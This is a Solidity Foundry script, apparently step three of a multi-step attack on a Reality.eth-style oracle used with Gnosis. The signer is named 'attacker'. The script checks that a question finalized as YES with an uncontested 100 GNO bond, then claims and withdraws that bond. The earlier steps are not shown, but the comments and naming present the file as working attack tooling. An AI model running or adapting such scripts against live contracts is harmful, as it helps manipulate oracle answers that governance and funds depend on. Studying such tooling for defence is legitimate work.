// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Script.sol";
import "forge-std/console2.sol";
import "../src/Common.sol";

/// Step 3 (after a clean uncontested YES win): reclaim the 100 GNO winning bond.
/// If any counter-answer exists, getBond() != 100 GNO and this script aborts; build the
/// full answer history arrays from oracle events and call claimWinnings manually.
contract ClaimBond is Script, GnosisRealityCommon {
    function run() external {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        _checkCommon(false);

        string memory path = vm.envOr("PLAN_PATH", string("./plan.json"));
        string memory json = vm.readFile(path);
        bytes32 questionId = vm.parseJsonBytes32(json, ".questionId");
        IRealityOracle oracle = IRealityOracle(ORACLE);
        require(oracle.resultFor(questionId) == bytes32(uint256(1)), "question not YES");
        require(oracle.isFinalized(questionId), "not finalized");
        require(oracle.getBond(questionId) == 100 ether, "bond != 100 GNO (counter-answer history exists)");
        require(oracle.balanceOf(attacker) == 0, "attacker already has oracle credit");

        bytes32[] memory hh = new bytes32[](1); hh[0] = bytes32(0);
        address[] memory addrs = new address[](1); addrs[0] = attacker;
        uint256[] memory bonds = new uint256[](1); bonds[0] = 100 ether;
        bytes32[] memory answers = new bytes32[](1); answers[0] = bytes32(uint256(1));

        vm.startBroadcast(pk);
        oracle.claimWinnings(questionId, hh, addrs, bonds, answers);
        oracle.withdraw();
        vm.stopBroadcast();
        console2.log("claimed 100 GNO bond");
    }
}
